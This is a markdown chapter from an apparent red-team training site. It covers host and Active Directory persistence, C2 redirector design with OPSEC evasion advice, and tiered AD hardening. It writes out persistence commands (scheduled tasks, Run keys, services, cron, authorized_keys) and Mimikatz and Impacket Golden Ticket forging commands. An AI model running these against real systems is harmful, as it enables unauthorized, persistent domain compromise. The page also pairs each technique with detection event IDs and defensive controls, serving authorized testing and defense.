---
title: "Red Team Tradecraft: Persistence, C2 Operations & Hardening"
description: "End-to-end red-team operations manual: host and AD persistence syntax (Golden/Silver Tickets, schtasks, registry, services, WMI, cron/systemd), C2 redirector architecture & OPSEC, tiered AD hardening, engagement lifecycle, and authoritative references."
chapter: 12
phase: "Red Team Operations"
difficulty: "advanced"
order: 12
tags: ["red-team", "persistence", "golden-ticket", "c2", "opsec", "hardening", "playbook"]
relatedLinks:
  - label: "Metasploit & Meterpreter Post-Exploitation"
    href: "/blog/metasploit-post-exploitation/"
  - label: "Lab Environments & Topologies"
    href: "/labs/"
---

## The End-to-End Red Team Kill Chain

Red teaming is **goal-oriented adversary emulation**—measuring how well **people, telemetry, processes, and architectural controls** withstand a realistic intrusion from external recon through objective completion and incident response.

```text
1. Scope & RoE  ──>  2. Recon & OSINT  ──>  3. Initial Access  ──>  4. Host Triage & PrivEsc
                                                                            │
8. Reporting & Cleanup  <──  7. Objectives  <──  6. AD Dominance & Persistence  <──  5. Creds & Pivoting
```

---

## 1. Host & Active Directory Persistence Mechanisms

Persistence preserves access across reboots, password resets, and routine cleanup. **Record every artifact created** so authorized teardown removes 100% of operator modifications.

### Host-Level Persistence (Windows & Linux)

| Platform | Mechanism | Event / Telemetry | Example Command |
|---|---|---|---|
| **Windows** | Scheduled Task | Windows `4698` / Sysmon `1` | `schtasks /create /tn "HealthSync" /tr "C:\Temp\agent.exe" /sc onlogon /rl highest` |
| **Windows** | Registry Run Key | Sysmon `13` (RegistryEvent) | `reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Sync /d "C:\Temp\agent.exe" /f` |
| **Windows** | Windows Service | System `7045` / Security `4697` | `sc create SyncSvc binPath= "C:\Temp\agent.exe" start= auto` |
| **Windows** | WMI Event Subscription | Sysmon `19`, `20`, `21` | Fileless `__EventFilter` + `CommandLineEventConsumer` bound via `__FilterToConsumerBinding` |
| **Windows** | DLL Search-Order Hijack | Sysmon `7` (ImageLoad) | Unsigned proxy DLL dropped beside signed executable |
| **Linux** | Cron / `systemd` timer | `auditd` / `/var/log/cron` | `(crontab -l 2>/dev/null; echo "@reboot /tmp/agent") \| crontab -` |
| **Linux** | SSH `authorized_keys` | `/var/log/auth.log` | `echo "<PUBKEY>" >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys` |

### Active Directory Domain Persistence

- **Golden Ticket (forged TGT):** Encrypted using the compromised **`krbtgt`** account's AES-256 (preferred over RC4 `0x17`) key. Allows impersonating any domain user until `krbtgt` is **rotated twice** (at least 10 hours apart to allow replication and existing TGT expiry).

```cmd
# Windows (Mimikatz — lab only; AES-256 avoids noisy RC4 downgrade alerts)
kerberos::golden /user:Administrator /domain:corp.local /sid:<DOMAIN_SID> /aes256:<KRBTGT_AES256> /ptt
```

```bash
# Linux (Impacket ticketer.py -> .ccache)
impacket-ticketer -aesKey <KRBTGT_AES256> -domain-sid <DOMAIN_SID> -domain corp.local Administrator
export KRB5CCNAME=Administrator.ccache
```

- **Silver Ticket (forged TGS):** Encrypted with a target service account's hash (`CIFS`, `HTTP`, `MSSQL`). Never contacts the KDC—eliminating Event ID `4769` on the Domain Controller.
- **Skeleton Key:** In-memory patch to DC `lsass.exe` adding a master password alongside valid passwords (cleared on reboot; blocked by PPL/Credential Guard).
- **`AdminSDHolder` / `SDProp` Backdoor:** Granting a controlled account rights on `CN=AdminSDHolder,CN=System,...` causes `SDProp` to re-apply those rights to all protected groups every 60 minutes.
- **GPO Persistence:** Pushing an immediate scheduled task or startup script via a compromised Group Policy Object.

---

## 2. Command & Control (C2) Architecture & OPSEC

Resilient authorized red-team infrastructure isolates the Team Server behind disposable edge redirectors:

```text
Target Host ──[ HTTPS / DNS ]──> Edge Redirector (Nginx / Caddy) ──> Team Server (Private VLAN)
                                  └─ Non-matching URI / UA ────────> Benign Decoy Site
```

### Core C2 OPSEC Rules

1. **Segregate Redirectors:** Never expose the Team Server IP directly to targets. Filter strictly by URI path, User-Agent, or mTLS headers; redirect scanners and defenders to a benign site.
2. **Realistic Traffic Profiles:** Configure beacon intervals with **jitter** (e.g., `60s ± 35%`), blend headers with legitimate HTTPS egress, and avoid default framework certificates/strings.
3. **Minimize Disk Drops:** Prefer in-memory execution (BOFs, reflective loaders) over dropping raw binaries into `C:\Users\Public` or `/tmp`.
4. **Timestamped Operator Logging:** Log every source IP, command, created file, registry key, user/group modification, and credential touched to support instant Blue Team deconfliction and complete cleanup.

---

## 3. Prioritized Hardening & Blue Team Playbook

Prioritize controls that **eliminate entire attack classes**, not individual tool signatures:

| Tier | Defensive Control | Attack Class Eliminated |
|---|---|---|
| **Identity** | **Tiered Admin Model** (Tier 0/1/2) + PAWs | Prevents workstation compromises from exposing Domain Admin creds |
| **Identity** | **Protected Users** + **Credential Guard** + **RunAsPPL** | Blocks NTLM fallback, WDigest cleartext, and user-mode LSASS dumps |
| **Identity** | **gMSA** + 25+ char randomized passwords | Removes practical Kerberoasting cracking risk |
| **Identity** | Rotate `krbtgt` **twice** (10+ hours apart) during IR | Invalidates all forged Golden Tickets |
| **Network** | Require **SMB Signing**, **LDAP Signing & EPA**, disable **LLMNR/NBT-NS/WPAD** | Neutralizes Responder poisoning and `ntlmrelayx` relaying |
| **Network** | Deploy **LAPS** + block workstation-to-workstation `445`/`5985`/`3389` | Stops horizontal lateral movement via reused local admin hashes |
| **AD Hygiene** | `ms-DS-MachineAccountQuota = 0` + monthly BloodHound ACL audits | Eliminates noPac, RBCD, and stray `GenericAll`/`WriteDacl` paths |
| **Endpoint** | HVCI + Vulnerable Driver Blocklist + **Sysmon** (`1,3,6,7,8,10,11,13,19-21`) | Blunts BYOVD and illuminates memory/persistence telemetry |
| **Auditing** | High-signal alerts on EID **`4662`**, **`4769` (`0x17`)**, **`7045`**, **`4698`**, **`4886`** | Catches DCSync, Kerberoasting, services, tasks, and AD CS abuse |

---

## 4. Engagement Lifecycle Checklist

1. **Pre-Engagement:** Signed authorization, explicit IP/domain scope, emergency stop contacts, and deconfliction channel.
2. **External:** Passive OSINT → DNS/CT logs → full TCP + priority UDP → web/vhost/API testing.
3. **Internal Foothold:** SMB signing → LLMNR/relay exposure → shares/GPP → password policy before spraying.
4. **Privilege Escalation:** Native token/service triage (`whoami /all`, `sudo -l`, `ss -lntp`) → targeted checks → manual verification.
5. **Domain Expansion:** BloodHound graph → ACLs/delegation/AD CS → Kerberoasting/AS-REP → `DCSync` (in scope only).
6. **Cleanup & Reporting:** Revert every persistence artifact; deliver executive summary, prioritized remediation plan, and reproducible technical evidence.

---

## References

- Microsoft Learn — [Securing Privileged Access (Tier Model & PAWs)](https://learn.microsoft.com/en-us/security/privileged-access-workstations/privileged-access-access-model)
- Microsoft Learn — [Resetting the `krbtgt` Account Password](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-the-krbtgt-password)
- MITRE ATT&CK — [T1558.001: Golden Ticket](https://attack.mitre.org/techniques/T1558/001/), [T1053.005: Scheduled Task](https://attack.mitre.org/techniques/T1053/005/), [T1090.002: External Proxy / Redirectors](https://attack.mitre.org/techniques/T1090/002/)
